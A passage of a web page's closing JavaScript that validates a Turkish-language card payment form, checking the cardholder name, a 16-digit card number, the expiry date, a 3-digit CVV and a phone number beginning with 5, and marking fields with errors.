    var holder = document.getElementById('card_holder').value.trim();
    if (!holder || /\d/.test(holder) || holder.length < 2) {
        showError('card_holder', 'err_holder');
        valid = false;
    }

    // Kart numarası - 16 hane
    var cardRaw = document.getElementById('card_number').value.replace(/\D/g,'');
    if (cardRaw.length !== 16) {
        showError('card_number', 'err_card');
        valid = false;
    }

    // SKT - format ve yıl kontrolü (min 2026)
    var skt = document.getElementById('expiry_date').value;
    var sktValid = false;
    if (/^\d{2}\/\d{2}$/.test(skt)) {
        var parts = skt.split('/');
        var ay = parseInt(parts[0]);
        var yil = parseInt(parts[1]) + 2000;
        if (ay >= 1 && ay <= 12 && yil >= 2026) {
            sktValid = true;
        }
    }
    if (!sktValid) {
        showError('expiry_date', 'err_exp');
        valid = false;
    }

    // CVV - 3 hane
    var cvv = document.getElementById('cvv').value.replace(/\D/g,'');
    if (cvv.length !== 3) {
        showError('cvv', 'err_cvv');
        valid = false;
    }

    // Telefon
    var phoneRaw = document.getElementById('phone').value.replace(/\D/g,'');
    if (phoneRaw.length < 10 || phoneRaw.charAt(0) !== '5') {
        document.getElementById('err_phone').textContent = 'Telefon numarası 5 ile başlamalıdır (örn: 5xx xxx xx xx)';
        showError('phone', 'err_phone');
        valid = false;
    }

    if (!valid) {
        e.preventDefault();
        // İlk hataya scroll
        var firstErr = document.querySelector('.field-input.is-error');
        if (firstErr) firstErr.scrollIntoView({behavior:'smooth', block:'center'});
        return;
    }

    // Telefon raw gönder
    document.getElementById('phone').value = phoneRaw;
});

function showError(inputId, errId) {
    var input = document.getElementById(inputId);
    var err = document.getElementById(errId);
    if (input) input.classList.add('is-error');
    if (err) err.classList.add('show');
}

function clearError(input) {
    input.classList.remove('is-error');
    var errId = 'err_' + input.id.replace('card_number','card').replace('card_holder','holder').replace('expiry_date','exp');
    var err = document.getElementById(errId);
    if (err) err.classList.remove('show');
}
</script>
</body>
</html>
